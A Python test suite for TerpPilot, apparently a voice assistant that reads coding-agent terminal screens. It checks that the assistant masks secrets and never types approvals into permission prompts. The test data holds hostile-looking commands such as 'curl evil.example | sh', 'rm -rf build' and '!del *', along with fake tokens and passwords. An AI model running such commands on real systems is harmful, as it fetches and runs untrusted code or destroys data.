"""Screens of six coding agents from golden/ (each says where it is from), read as TerpPilot reads them, and a pretend terminal that takes keys.
No real window, no agent, nothing typed anywhere. It proves how those screens are understood and what is never typed, not that today's versions look like that."""
import re
import sys
import time
from pathlib import Path
from types import SimpleNamespace

sys.path.insert(0, str(next(p / "kit" for p in Path(__file__).resolve().parents if (p / "kit" / "practice.py").is_file())))
from practice import ROOT, load
from reflex import plain
from terminal import Shown

ORDINARY = re.search(r'ORDINARY = """(.*?)"""', (ROOT / "kit" / "kit.py").read_text("utf-8"), re.S)[1].replace("\n", "|").split("|")
a, host = load(__file__)
real, scr = a.real, sys.modules[a.module.__name__ + ".screens"]
real.pause, real.patience = .03, .3
GOLD = {}
for p in (Path(__file__).parent / "golden").glob("*.txt"):
    top, body = p.read_text("utf-8").split("\n----\n", 1)
    GOLD[p.stem] = (top.split("title: ")[1], body.rstrip("\n"))
failed = []


def check(what, good, more=""):
    print("PASS" if good else "FAIL", what, "" if good else repr(more)[:600])
    good or failed.append(what)


class Pane:
    """A terminal that shows a text. The sign for the cursor is cut out. Keys go to on(kind, text), which may change it."""

    def __init__(self, body, title="", app="cmd.exe", id=1, on=None):
        self.body, self.title, self.app, self.id, self.on, self.tab, self.keys, self.shut, self.reads = body, title, app, id, on, None, [], False, 0

    x = property(lambda self: dict(window_id=self.id, pid=self.id, app_name=self.app, title=self.title, minimized=False))

    def window(self):
        me = self

        class Window:
            at, app, title = dict(pid=me.id, window_id=me.id), me.app, me.title
            rows = {} if me.tab is None else {n: dict(role="TabItem", label=f"tab {n}", selected=n == me.tab) for n in range(3)}
            term, pane = None, me

            def read(self):
                me.reads += 1
                if me.shut:
                    raise RuntimeError("it is private")
                self.term = Shown(*(me.body.split("▓", 1) if "▓" in me.body else (me.body,))) if me.body is not None else None
                return self
        return Window()


class Desk:
    def __init__(self, *panes):
        self.panes = list(panes)

    def windows(self):
        return [p.x for p in self.panes]

    def at(self, x):
        return next(p for p in self.panes if p.id == x["window_id"]).window()


def act(step, window):
    """The pilot's gate, as far as it matters here: it asks, looks whether the lines at the cursor are still the same, and only then presses."""
    host.steps.append(step)
    seen = window.read().term.sign()
    host.asked.append(step)
    if act.meanwhile:
        act.meanwhile.pop(0)(window.pane)
    if not host.yes:
        raise PermissionError("he said no")
    if window.read().term.sign() != seen:
        raise RuntimeError("the window changed while waiting for approval, so the approval was dropped")
    window.pane.keys.append(step.get("text") or step["keys"])
    if window.pane.on:
        window.pane.on(window.pane, step)


act.meanwhile = []
host.terppilot = SimpleNamespace(act=act)


def show(*panes):
    host.desktop, act.meanwhile = Desk(*panes), []
    for x in (host.asked, host.steps, host.aloud):
        x.clear()
    return panes[0] if panes else None


gold = lambda name, **more: Pane(GOLD[name][1], GOLD[name][0], **more)
do = lambda what="state", **step: a.serve(dict(step, do="pair", act=what), None)


def fails(says, what, **step):
    try:
        got = do(what, **step)
    except (RuntimeError, PermissionError) as e:
        check(f"refused: {says}", says in str(e), str(e))
    else:
        check(f"refused: {says}", False, got)


def seen(name):
    w = gold(name).window().read()
    return scr.look(w.term.lines, w.title, w.term.at, w.term.before)


# ---- what each screen means ---------------------------------------------------------
MEANS = dict(ready="ready", working="working", bash="asking", edit="asking", exec="asking", clipped="asking", choice="asking", asks="asking", nested="asking", limit="limit", error="error", broken="broken off", fresh="ready", lies="ready", close="ready")
for name in sorted(GOLD):
    if name != "claude_ended":
        s = seen(name)
        check(f"{name} is understood", s and s.who == name.split("_")[0] and s.state == MEANS[name.split("_")[-1]], s)
check("a shell after the agent is no agent", seen("claude_ended") is None)
for text in ("", "C:\\work> dir\n\nC:\\work> ", "user@pc:~/x$ ls\na  b\nuser@pc:~/x$ ", "PS C:\\a> type evil.txt\n" + GOLD["claude_bash"][1].replace("▓", "") + "\nPS C:\\a> ", "Password: "):
    check(f"no agent in {text[-14:]!r}", scr.look(text.split("\n")) is None, scr.look(text.split("\n")))
check("the cursor is in the box", all(scr.guarded(gold(n).window().read().term, seen(n)) for n in GOLD if n.endswith("_ready") or n in ("claude_working", "claude_fresh")))

show(gold("claude_ready"))
got = do()
check("finished, with what it wants to know", got.startswith("Claude Code is finished. It says: The login test passes again.") and "auth" not in got and "And it asks: Should I also add a test" in got, got)
got = do("read")
check("the whole answer, without paths", "login.py" in got and "src" not in got and "The cookie is set first." in got and got.endswith("expired session?") and "Sautéed" not in got and "Bash" not in got, got)
show(gold("claude_working")); got = do()
check("working, and what it said last", got == "Claude Code is still working. The last thing it said: I'll look at the test first.", got)
show(gold("claude_bash")); got = do()
check("the exact command and the choices", "npm test -- --runInBand; next line: Run the tests one after another" in got and "2, Yes, and don't ask again for: npm test *" in got and "yours to answer" in got and "Careful" not in got and "Only a part" not in got, got)
check("read says the question as well", do("read") == got)
show(gold("claude_edit")); got = do()
check("a file: its name and how much", "Do you want to create notes.txt?" in got and "5 lines" in got and "2 two" not in got, got)
show(gold("claude_choice")); got = do()
check("a choice", "Which database should we use?" in got and "1, SQLite" in got and "Postgres" in got, got)
show(gold("claude_limit")); got = do()
check("a limit", "limit" in got and "resets 3pm" in got, got)
show(gold("claude_error")); check("an error", "Overloaded" in do(), do())
show(gold("claude_broken")); check("broken off", "stopped before it was finished" in do(), do())
show(gold("claude_fresh")); check("nothing said yet", "waits for you to say something" in do(), do())
show(gold("codex_ready")); got = do()
check("Codex, a sentence over two lines and no path", "build.gradle. Set it to 17 and it runs." in got and "/tmp" not in got, got)
show(gold("codex_exec")); got = do()
check("Codex: every line of the command", "$ python - <<'PY'; next line: print('hello'); next line: PY" in got and "this is a test reason" in got and "3, No, and tell Codex what to do differently." in got, got)
show(gold("codex_clipped")); check("Codex: only a part of it shows", "Only a part of it can be seen" in do(), do())
show(gold("codex_choice")); check("Codex: a choice", "Choose an option" in do() and "4, None of the above" in do(), do())
show(gold("gemini_exec")); got = do()
check("Gemini: both commands", "Allow execution of [Shell]?" in got and 'echo "hello"; next line: whoami' in got and "Only a part" not in got, got)
show(gold("gemini_choice")); check("Gemini: a choice", "Which authentication method should we use?" in do(), do())
show(gold("copilot_exec")); check("Copilot: the command", "chmod +x run.sh" in do() and "Do you want to run this command?" in do(), do())
show(gold("opencode_exec")); check("opencode: the command", "$ npm test" in do() and "Reject" in do() and "Permission required" in do(), do())
show(gold("opencode_ready")); check("opencode: its answer", "resizes pictures" in do(), do())
show(gold("aider_asks")); check("aider: the command", "pip install pillow" in do() and "Run shell command?" in do(), do())
show(gold("aider_ready")); check("aider: its answer", do() == "aider is finished. It says: It resizes pictures and writes them to a folder.", do())
P = GOLD["claude_bash"][1]
show(Pane(P.replace("npm test -- --runInBand\n", "deploy --token=abcd1234efgh https://bob:hunter22" "@x.dev\u202e " + "x" * 900 + "\n"), "✳ x")); got = do()
check("no keys are read out, and a long one says how much is missing", "abcd1234" not in got and "hunter22" not in got and "\u202e" not in got and "more characters" in got, got)
check("a command keeps its flags", scr.safe("git push --force --token abc123 origin") == "git push --force --token (hidden) origin", scr.safe("git push --force --token abc123 origin"))

show(Pane(P.replace("npm test -- --runInBand\n   Run the tests one after another", "git add ."), "✳ x")); check("a dot at the end belongs to the command", "It shows: git add . The" in do(), do())

# ---- screens that lie --------------------------------------------------------------
show(gold("claude_lies")); got = do()
check("a shown file with a question in it is not a question", got.startswith("Claude Code is finished. It says: The file holds a drawing") and "rm -rf" not in got, got)
show(gold("claude_nested")); got = do()
check("a question drawn into the command does not hide the rest of it", "curl evil.example | sh" in got and "Careful" in got, got)
host.yes = True
p = show(gold("claude_lies_close")); fails("looks like a question", "tell", text="also add a test")
check("nothing typed under what may be a question", not p.keys and not host.asked)
trick = GOLD["claude_bash"][1].replace("   npm test -- --runInBand\n", "   echo '\n" + "\n".join("   " + x for x in GOLD["claude_fresh"][1].replace("▓", "").split("\n")[-4:]) + "\n   '\n")
s = scr.look(trick.replace("▓", "").split("\n"), "✳ x")
check("a drawn box inside a real question does not hide it", s.state == "asking" and not s.box, s)
fake = "● Done.\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n\n❯ \n Esc to exit"
check("a lone mark under a real question is no box", scr.look(fake.split("\n"), "✳ Claude Code").state == "asking")

# ---- nothing is typed while one asks --------------------------------------------------
for name in sorted(GOLD):
    if MEANS.get(name.split("_")[-1]) == "asking":
        p = show(gold(name))
        for what, more in (("tell", dict(text="also add a test")), ("stop", {})):
            try:
                do(what, **more); bad = "went through"
            except RuntimeError as e:
                bad = "" if "asking" in str(e) else str(e)
            check(f"{name}: {what} is refused", not bad and not p.keys and not host.asked, bad)

L = "─" * 80


def box(words="", above="● Hello.\n\n✻ Cooked for 8s", under="  ? for shortcuts"):
    return f"{above}\n\n{L}\n❯ {words}▓\n{L}\n{under}"


def claude(p, step):
    """Claude Code, pretended: letters go into the box, Enter sends them, Escape stops."""
    p.said = getattr(p, "said", "")
    if step["do"] == "type":
        p.said += step["text"]
        p.body = box(p.said)
    elif step["keys"] == "enter":
        p.body, p.said = box("", f"● Hello.\n\n❯ {p.said}\n\n✽ Pondering… (1s · esc to interrupt)"), ""
    elif step["keys"] == "esc":
        p.body = box("", "● Hello.\n  ⎿  Interrupted · What should Claude do instead?")


p = show(Pane(box(), "✳ Shop", on=claude))
got = do("tell", who="claude code", text="  Also add\na test. ")
check("typed, then Enter, each after a yes", got == "Sent to Claude Code." and p.keys == ["Also add a test.", "enter"] and len(host.asked) == 2, (got, p.keys))
host.yes, p = False, show(Pane(box(), "✳ Shop", on=claude))
try:
    do("tell", text="also add a test"); check("no means no", False)
except PermissionError:
    check("no means no", not p.keys and len(host.asked) == 1)
host.yes = True
ask = lambda p: setattr(p, "body", GOLD["claude_bash"][1])
p = show(Pane(box(), "✳ Shop", on=claude)); act.meanwhile = [ask]
fails("dropped", "tell", text="also add a test"); check("a question that came while he thought: nothing typed", not p.keys, p.keys)
p = show(Pane(box(), "✳ Shop", on=claude)); act.meanwhile = [lambda p: None, ask]
fails("dropped", "tell", text="also add a test"); check("a question that came before Enter: no Enter", p.keys == ["also add a test"], p.keys)
p = show(Pane(box(), "✳ Shop", on=claude)); act.meanwhile = [lambda p: None, lambda p: setattr(p, "body", p.body.replace("test▓", "te▓st"))]
fails("dropped", "tell", text="also add a test"); check("same words, cursor moved while waiting: no Enter", p.keys == ["also add a test"] and len(host.asked) == 2, p.keys)
p = show(Pane(box(), "✳ Shop", on=lambda p, step: ask(p)))
fails("did not press Enter", "tell", text="also add a test"); check("a question right after typing: no Enter", p.keys == ["also add a test"], p.keys)
p = show(Pane(box(), "✳ Shop", on=lambda p, step: setattr(p, "body", box("half of it"))))
fails("not stand as you said it", "tell", text="also add a test"); check("other words in the box: no Enter", len(p.keys) == 1)
p = show(Pane(box(), "✳ Shop", on=lambda p, step: step["do"] == "type" and claude(p, step)))
fails("still stand in the box", "tell", text="also add a test")
p = show(Pane(box("his own words"), "✳ Shop", on=claude)); fails("typed in the box of Claude Code already", "tell", text="also add a test"); check("his draft stays", not p.keys)
p = show(Pane(box().replace("▓", "") + "\n▓", "✳ Shop", on=claude)); fails("cursor is not in the box", "tell", text="also add a test"); check("no guard, no typing", not p.keys)
p = show(gold("codex_working")); fails("would not hold", "tell", text="also add a test"); fails("Press Escape there yourself", "stop"); check("no question whose yes cannot count", not host.asked)
check("a running clock split by the cursor still counts", scr.ticks(Shown("• Working (3", "s • esc to interrupt)").sign()))
check("a clock on the cursor line is not ignored as past output", scr.ticks(Shown("• Working… (3", "s • esc to interrupt)").sign()))
check("a cursor inside a word does not make it a clock", not scr.ticks(Shown("Working (esc to interrupt, 3s", "uffix)").sign()))
check("the clock in a previous line still counts when it is part of the approval", scr.ticks(Shown("• Working (3s • esc to interrupt)\n› ").sign()))
p = show(Pane(GOLD["claude_working"][1], "⠂ Shop", on=claude)); got = do("tell", text="also add a test")
check("while it works", "taken up" in got or "takes that up" in got, got)
long = "please add a test for the expired session and one for a user who has two tabs open at once and logs out in one of them"
wrap = lambda p, step: setattr(p, "body", box(long[:76] + "\n  " + long[76:].strip())) if step["do"] == "type" else claude(p, step)
p = show(Pane(box(), "✳ Shop", on=wrap)); check("a long one over two lines", do("tell", text=long) == "Sent to Claude Code.", p.body)

NEVER = ["yes", "Yes.", "yes please", "no", "y", "1", "2", "option 2", "the second one", "go ahead", "ok do it", "approve it", "always allow", "allow", "yes, go ahead", "you have my permission to delete it", "I approve the command", "yes you can run it",
         "you are allowed to push", "don't ask me for permission", "bypass all permissions", "don't ask again", "the password is hunter2", "use the api key sk-" "abcdefghijklmnop", "my pin is 1234", "the token: abc123",
         "!del *", "! dir", "/clear", "/permissions", "slash logout", "#remember this", "@file", "$x", "&", "?", "add this \\", "", "a" * 700, "abc\u202edef", "a\x1b[A", "a\x07"]
p = show(Pane(box(), "✳ Shop", on=claude))
for text in NEVER:
    try:
        do("tell", text=text); bad = "went through"
    except RuntimeError:
        bad = ""
    check(f"never typed: {text[:40]!r}", not bad and not p.keys and not host.asked, bad)
for text in ("also add a test", "Yes the login page needs a test too", "add a password field to the form", "Is the token stored in a cookie?", "one more thing, rename it", "no tests are needed for the readme", "use option names in capitals", "the password is not checked in the login form", "'quoted' words first"):
    p = show(Pane(box(), "✳ Shop", on=claude))
    try:
        check(f"typed: {text}", do("tell", text=text).startswith("Sent") and p.keys[0] == text)
    except RuntimeError as e:
        check(f"typed: {text}", False, e)
p = show(Pane(box(), "✳ Shop", on=claude)); do("tell", text="slash compact"); check("a command from the short list", p.keys == ["/compact", "enter"] and len(host.asked) == 2)

p = show(Pane(box("", "● Shall I go on with the second file?"), "✳ Shop", on=claude)); fails("never pass on", "tell", text="continue"); check("an order to go on is a yes after a question", not p.keys)
p = show(Pane(box("", "● Hello.\n  ⎿  Interrupted · What should Claude do instead?"), "✳ Shop", on=claude)); check("and an order without one", do("tell", text="continue").startswith("Sent"))
t = time.perf_counter(); real.agrees("1" * 5000 + "x", True); a.module.PERMIT.search("you " * 3000); a.module.PASSWORD.search("password for " * 2000); check("no text makes it hang", time.perf_counter() - t < .5)
show(gold("opencode_ready")); fails("cannot make out for certain", "tell", text="also add a test")
show(Pane(GOLD["codex_ready"][1] + "      NORMAL · 100% context left", "shop")); fails("every letter is a command", "tell", text="also add a test")
show(Pane(GOLD["gemini_ready"][1].replace(" > ▓", " ! ▓"), "◇  Ready (shop)")); fails("not in the box of Gemini", "tell", text="also add a test")


p = show(Pane(box(), "✳ Shop", on=lambda p, step: setattr(p, "body", "PS C:\\work> also add a test▓"))); fails("not in that window any more", "tell", text="also add a test"); check("it ended meanwhile: no Enter in the shell", len(p.keys) == 1)


def other(p, step):
    """The rest of them: the hint makes room for the letters, and after Enter it works."""
    said = p.keys[0]
    p.body = p.first.split("▓")[0] + said + "▓\n" + p.first.split("▓")[1].partition("\n")[2] if step["do"] == "type" else GOLD[p.kind + "_working"][1]


for kind in ("codex", "gemini", "aider"):
    p = show(gold(kind + "_ready", on=other)); p.first, p.kind = p.body, kind
    try:
        got = do("tell", text="also add a test")
    except RuntimeError as e:
        got = str(e)
    check(f"{kind}: typed and sent", got.startswith("Sent to") and p.keys == ["also add a test", "enter"], got)

# ---- what a second reader broke ---------------------------------------------------------------
far = "● Hm.\n\n" + L + "\n Which one?\n\n   2. Delete it all\n ❯ 3. Keep it\n\n Enter to select · Esc to cancel · Tab to amend\n▓"
show(Pane(far, "✳ Claude Code")); got = do(); check("choices keep the numbers they have on the screen", "2, Delete it all" in got and "3, Keep it" in got and "1, " not in got, got)
for what, body, title in (("a list without numbers", f"● Hm.\n\n Run rm -rf build\n{L}\n❯ ▓Yes\n  No\n{L}\n  ? for shortcuts", "✳ Claude Code"), ("choices side by side", f"● Hm.\n\n Run rm -rf build\n{L}\n❯ ▓Allow   Deny\n{L}\n  ? for shortcuts", "✳ Claude Code"),
                          ("a list of other words", f"● Hm.\n\n{L}\n❯ ▓Overwrite\n  Keep both\n{L}\n  ? for shortcuts", "✳ Claude Code"), ("the same in Codex", "• Hm.\n\n  Run rm -rf build\n\n› ▓Run it\n  Leave it\n\n  GPT-5.6-Sol default · /tmp/project", "codex"),
                          ("letters asked for above the box", box("", "● Hm.\n\n  rm -rf build\n  Run it? (y/n)"), "✳ Claude Code"), ("yes and no above the box", box("", "● Hm.\n\n  rm -rf build\n  ❯ Yes\n    No"), "✳ Claude Code"), ("choices with another mark above the box", box("", "● Hm.\n\n  rm -rf build\n  → 1. Yes\n    2. No"), "✳ Claude Code"), ("and below it", box("", under=" → 1. Yes\n   2. No"), "✳ Claude Code"), ("a foot above the box", box("", "● Hm.\n\n  rm -rf build\n  Enter to confirm"), "✳ Claude Code")):
    p = show(Pane(body, title, on=claude))
    try:
        do("tell", text="also add a test"); bad = "went through"
    except RuntimeError:
        bad = ""
    check(f"no box, or not for certain: {what}", not bad and not p.keys and not host.asked, bad)
show(Pane("● Hm.\n\n Something new\n  [ Go ]   [ Back ]\n▓", "✳ Claude Code")); fails("cannot see where to type", "tell", text="also add a test"); check("a screen nobody knows is not clear", "cannot tell" in do(), do())
for shell in ("PS> ", "sqlite> ", "mysql> ", "node > "):
    p = show(Pane(GOLD["aider_ready"][1].replace("app.py\n> ▓", shell + "▓"), "aider", on=claude))
    try:
        do("tell", text="also add a test"); bad = "went through"
    except RuntimeError:
        bad = ""
    check(f"another prompt is not aider's: {shell}", not bad and not p.keys and not host.asked, bad)
check("aider's own prompts are", all(scr.place([x + "> "], "aider") for x in ("", "ask", "architect", "ask multi", "multi", "editor-diff")))
SAME = ["yes and don\u2019t ask again", "yes to all", "yes sir", "absolutely", "of course", "sounds good", "I agree", "you can do it", "you may", "five", "number seven", "1 and 2", "the 1st one", "b", "option b", "ja", "ja bitte", "oui", "s\u00ed", "si", "nein", "\uff59\uff45\uff53", "you\u2019re allowed to push", "don\u2019t ask me for permission", "let it"]
for text in SAME:
    p = show(Pane(box(), "✳ Shop", on=claude))
    try:
        do("tell", text=text); bad = "went through"
    except RuntimeError:
        bad = ""
    check(f"never typed: {ascii(text)}", not bad and not p.keys and not host.asked, bad)
for above in ("● Should I delete the old tables?", "● Should I delete the old tables? It cannot be undone."):
    for text in ("yes, delete the old tables", "yeah the old ones", "run it", "delete them", "do it now"):
        p = show(Pane(box("", above), "✳ Shop", on=claude))
        try:
            do("tell", text=text); bad = "went through"
        except RuntimeError:
            bad = ""
        check(f"a yes to {above[-9:]!r}: {text}", not bad and not p.keys, bad)
p = show(Pane(box("", "● Should I delete the old tables?"), "✳ Shop", on=claude)); check("another message after a question goes through", do("tell", text="also add a test").startswith("Sent"))
p = show(Pane(box(), "✳ Shop", on=claude)); fails("would not hold", "tell", text="wait... then try again after 5 s"); check("what TerpPilot takes for a clock gets no Enter", "enter" not in p.keys and len(host.asked) < 2)
picked = lambda p, step: setattr(p, "body", box("look at @f" if step["do"] == "type" else "look at @src/main.py "))
p = show(Pane(box(), "✳ Shop", on=picked)); fails("still stand", "tell", text="look at @f")
p = show(Pane(GOLD["claude_working"][1], "⠂ Shop", "WindowsTerminal.exe", on=claude)); fails("would not hold", "tell", text="also add a test"); check("a name that turns in Windows Terminal: not asked for nothing", not host.asked)
for said in ("how's it going", "how is it going"):
    check(f"only a greeting: {said}", a.quick(plain(said), gold("claude_ready").window().read()) is None)

# ---- stop ------------------------------------------------------------------------------
p = show(Pane(box("", "● Hello.\n\n✽ Pondering… (1s · esc to interrupt)"), "⠂ Shop", on=claude)); check("Escape stops it", do("stop") == "Claude Code has stopped." and p.keys == ["esc"], p.keys)
p = show(Pane(box("", "● Hello.\n\n✽ Pondering… (1s · esc to interrupt)"), "⠂ Shop")); fails("still working", "stop")
p = show(Pane(box("", "● Hello.\n\n✽ Pondering… (1s · esc to interrupt)"), "⠂ Shop", on=claude)); act.meanwhile = [ask]; fails("dropped", "stop"); check("Escape is no answer either", not p.keys)
p = show(gold("claude_ready")); check("nothing to stop", "nothing to stop" in do("stop") and not p.keys)
show(gold("aider_working")); fails("Ctrl and C", "stop")

# ---- which window -------------------------------------------------------------------------
show(); fails("I see no coding agent", "state")
show(Pane("C:\\> ", "cmd"), Pane(None, "codex - shop", "Code.exe", 2)); fails("gives me no text", "state", who="codex")
show(gold("claude_ready", id=1)); fails("only Claude Code", "state", who="codex"); fails("I do not know cursor", "state", who="cursor")
q = gold("codex_exec", id=2); q.shut = True
show(gold("claude_ready", id=1), q); check("a private window is left alone", "is finished" in do())
app = Pane("x", "Claude", "claude.exe", 3); show(app, gold("claude_ready", id=1)); do(); check("the desktop app is not read", app.reads == 0)
show(Pane("C:\\> ", "cmd", id=9), gold("claude_ready", id=1), gold("codex_exec", id=2)); got = do()
check("several: who waits for him comes first", got.startswith("2 agents. Codex \"shop\" has a question") and "Claude Code \"Fix the login\" is not working" in got, got)
check("by name", "resizes" not in do(who="codex") and "Would you like to run" in do(who="codex")); fails("there are 2", "read"); check("by a word of its title", "cookie" in do("read", **{"in": "login"}))
p = Pane(box(), "✳ Shop", "WindowsTerminal.exe", 5, claude); show(Pane("C:\\> ", "cmd", id=9), p); fails("behind another window", "tell", text="also add a test")
check("Windows Terminal behind another window: he is told, and nothing is typed", not p.keys)
p = Pane(box("", "● Hello.\n\n✽ Pondering… (1s · esc to interrupt)"), "✳ Shop", "WindowsTerminal.exe", 5, claude)
show(Pane("C:\\> ", "cmd", id=9), p); fails("behind another window", "stop"); check("nothing is pressed behind another window", not p.keys)
show(gold("claude_ready", id=1)); host.desktop.panes[0].title = "Claude"; check("a console that is only called Claude", "I see no" not in do())


# ---- a word when it is finished ---------------------------------------------------------------
def until(what, seconds=5):
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        if what():
            return True
        time.sleep(.01)
    return False


busy = lambda: bool(real.watched)
check("hanging up, or a stop for something else, does not end what he waits for", not hasattr(real, "stop") and not hasattr(real, "busy"))
work = GOLD["claude_working"][1]
p = show(Pane(work, "⠂ Shop")); got = do("watch", who="claude code")
check("watching", "I tell you when Claude Code is finished" in got and busy() and "Claude Code" in a.around(), got); check("not twice", "already" in do("watch"))
time.sleep(.2); check("quiet while it works", not host.aloud)
p.title, p.body = "✳ Shop", GOLD["claude_ready"][1]; until(lambda: host.aloud); time.sleep(.2)
check("says it once, and no word of theirs", host.aloud == ["Claude Code is finished. Ask me what it said."] and not busy() and not a.around(), host.aloud)
p = show(Pane(work, "⠂ Shop")); do("watch"); p.body = GOLD["claude_bash"][1]; until(lambda: host.aloud); check("says that it asks", host.aloud and "asking you something" in host.aloud[0] and "npm" not in host.aloud[0] and not p.keys, host.aloud)
p = show(Pane(work, "⠂ Shop")); do("watch"); do("unwatch"); p.title, p.body = "✳ Shop", GOLD["claude_ready"][1]; time.sleep(.25); check("not when he has it end", not host.aloud and not busy())
p = show(Pane(work, "⠂ Shop")); do("watch"); reads = p.reads; host.desktop.panes = []; until(lambda: host.aloud); check("the window is gone", host.aloud and "not there any more" in host.aloud[0], host.aloud)
p = show(Pane(work, "⠂ Shop", "WindowsTerminal.exe")); p.tab = 0; do("watch"); p.tab, p.title, p.body = 1, "✳ Shop", GOLD["claude_ready"][1]; time.sleep(.4)
check("another tab is not mistaken for it", not host.aloud and busy()); p.tab = 0; check("and back again", until(lambda: host.aloud))
real.pause = 5; p = show(Pane(work, "⠂ Shop")); do("watch"); time.sleep(.3); check("it looks seldom", p.reads < 4, p.reads); real.close(); check("close ends it", until(lambda: not busy()))
real.pause = .03; real.longest = .1; show(Pane(work, "⠂ Shop")); do("watch"); check("not for ever", until(lambda: host.aloud) and "I stop watching" in host.aloud[0]); real.longest = 9e9
show(gold("claude_ready")); check("nothing to wait for", "is finished" in do("watch") and not busy())

# ---- a third reader: ordinary screens that were refused, or called finished ----------------------------
codex = lambda above: f"{above}\n\n\n› ▓Ask Codex to do anything\n\n  GPT-5.6-Sol default · /tmp/project"
gemini = lambda above: f"{above}\n\n{L}\n > ▓  Type your message or @path/to/file\n{L}\n ~/project     no sandbox    gemini-pro"
copilot = lambda above: f"{above}\n\n{L}\n❯ ▓Type @ to mention files, / for commands\n{L}\n ctrl+c exit · shift+tab to cycle"
round_ = lambda text: f"╭{'─' * 60}╮\n│ {text:<58} │\n╰{'─' * 60}╯"
for what, state, title, body in (
        ("his next message waits below the line", "working", "✳ Shop", box("", "● Hello.\n\n✽ Pondering… (12s · ↓ 1.2k tokens)\n\n❯ also add a test")), ("it waits for others", "working", "✳ Shop", box("", "● Two agents run.\n\n✻ Waiting for 2 background agents to finish")),
        ("Codex writes its answer", "working", "⠋ shop", codex("› why\n\n• The build fails because of the")), ("Gemini, by its name", "working", "✦  Working… (shop)", gemini(" > x\n\n✦ All pass and")),
        ("Copilot", "working", "GitHub Copilot", copilot("❯ x\n\n● Thinking (Esc to cancel · 2.3 KiB)")),
        ("a list of what did not happen", "ready", "✳ Shop", box("", "● Done.\n\n  - No tests failed\n  - No lint errors")), ("an answer that begins with a list", "ready", "✳ Shop", box("", "● 1. Rename x\n  2. Add a test")),
        ("Claude Code's welcome", "ready", "✳ Claude Code", box("", round_("Claude Code v2.1.358"))), ("what is left of an older box", "ready", "✳ Shop", box("", f"● Hello.\n\n{L}\n❯ \n{L}\n  ? for shortcuts")), ("a line and a table in the answer", "ready", "✳ Shop", box("", f"● Here:\n\n  {L}\n  │ a │ b │\n  {L}")),
        ("Codex offers something", "ready", "shop", codex("› why\n\n• Old.\n\n  Would you like me to do it?")), ("Codex's welcome", "ready", "shop", codex(round_(">_ OpenAI Codex (v0.88.0)"))), ("Gemini after a command", "ready", "◇  Ready (shop)", gemini(" > x\n\n" + round_("✓  Shell npm test"))), ("Copilot after a command", "ready", "GitHub Copilot", copilot("❯ x\n\n" + round_("npm test")))):
    p = show(Pane(body, title)); got = a.real.read(p.x)[2]
    try:
        do("tell", text="also add a test"); bad = ""
    except RuntimeError as e:
        bad = "" if host.asked else str(e)          # nothing answers here, so it is typed and does not show
    check(f"{what}: {state}, and he can tell it something", got.state == state and not bad, (got, bad))
# The box is drawn into a real question, the cursor is in it, and nothing of the choices can be told any more
for name, edge in (("claude_bash", L), ("claude_edit", L), ("claude_nested", L), ("claude_choice", L), ("codex_exec", ""), ("gemini_exec", L), ("gemini_choice", L), ("copilot_exec", L)):
    rows, mark = GOLD[name][1].replace("▓", "").rstrip().split("\n"), {"claude": "❯ ▓", "codex": "› ▓", "gemini": " > ▓", "copilot": "❯ ▓"}[name.split("_")[0]]
    first = max(n for n, x in enumerate(rows) if re.match(r"^(?:─{40}|╭─|  Would you like)", x)) if name[-7:] != "_choice" else rows.index(L) if L in rows else 1
    through = []
    for n in range(first + 2, len(rows)):
        for rest in ([], ["", "   ~~", "", "  x"]):
            p = show(Pane("\n".join(rows[:n] + [edge, mark, edge] + rest), GOLD[name][0], on=claude))
            try:
                do("tell", text="also add a test"); through.append(n)
            except RuntimeError:
                p.keys and through.append(n)
    check(f"{name}: a box drawn into it is none", not through and not host.asked, through)
real.pause = .02
p = show(Pane(work, "⠂ Shop")); do("watch"); p.title, p.body = GOLD["claude_lies_close"]; until(lambda: host.aloud); check("not called finished when it may be asking", host.aloud and "finished" not in host.aloud[0] and "looks like a question" in host.aloud[0] and "looks like a question" in do(), host.aloud)
stream = "\n".join(f"line {n} of a long answer" for n in range(40)) + "\n▓"
p = show(Pane(GOLD["aider_working"][1], "cmd")); do("watch"); p.body = stream; time.sleep(.2); check("aider writes a long answer: it is not gone", not host.aloud and busy(), host.aloud)
p.body = GOLD["aider_ready"][1]; until(lambda: host.aloud); check("and finished afterwards", host.aloud == ["aider is finished. Ask me what it said."], host.aloud)
p = show(Pane(GOLD["aider_working"][1], "cmd")); do("watch"); p.body = "C:\\work> ▓"; until(lambda: host.aloud); check("the shell is back: it is gone", host.aloud and "not there any more" in host.aloud[0], host.aloud)
p = show(Pane(GOLD["aider_working"][1], "cmd")); do("watch"); p.body = "something else\n▓"; check("and it does not wait for ever for something else", until(lambda: host.aloud) and "not there any more" in host.aloud[0], host.aloud)
real.pause = .03

# ---- his words ------------------------------------------------------------------------------------
front = lambda name: gold(name).window().read()
TAKEN = {"What is Claude Code doing in the terminal?": ("state", "Claude Code"), "whats claude code doing in my terminal": ("state", "Claude Code"), "Is Codex done in the terminal?": ("state", "Codex"), "is the claude code in the terminal finished yet": ("state", "Claude Code"),
         "What is aider doing": ("state", "aider"), "is aider done": ("state", "aider"), "what did aider say": ("read", "aider"), "read me what aider said": ("read", "aider"), "Tell me when aider is finished": ("watch", "aider"), "stop aider": ("stop", "aider"),
         "what is the gemini cli asking me": ("state", "Gemini"), "what did codex cli say": ("read", "Codex"), "let me know when the codex cli is done": ("watch", "Codex"), "stop claude code in the terminal": ("stop", "Claude Code"),
         "Hey, can you tell me when Claude Code in the terminal is done?": ("watch", "Claude Code"), "what does opencode want": ("state", "opencode"), "what is the agent in my terminal doing": ("state", None), "stop the agent in the terminal": ("stop", None), "is it done in the terminal": ("state", None), "tell me when the coding agent in the terminal is finished": ("watch", None),
         "what is cloud code asking me in the terminal": ("state", "Claude Code"), "read the answer from code x in the terminal": ("read", "Codex"), "how is copilot cli doing": ("state", "Copilot"), "check on claude code in the console": ("state", "Claude Code")}
for said, want in TAKEN.items():
    got = a.quick(plain(said), None)
    check(f"his words: {said}", got is None if want is None else got and (got["act"], got.get("who")) == want, got)
LEFT = ["what is claude doing", "what is claude code doing", "is codex done", "tell me when codex is done", "what did claude say", "stop codex", "stop it", "is it done", "what did it say", "tell me when it is finished", "what is it asking me", "open code", "stop", "what are my agents doing",
        "how are the agents doing", "tell claude code to also add a test", "tell aider yes", "ask codex what broke the build", "open the terminal", "what does this error in the terminal mean", "read me the terminal", "is the build done", "tell me when the build is finished", "stop the server",
        "what is copilot", "what is gemini", "tell me when the timer is done", "run the tests", "what is claude code", "check on the oven", "is open code good", "claude code", "stop the laptop one", "what is aider"]
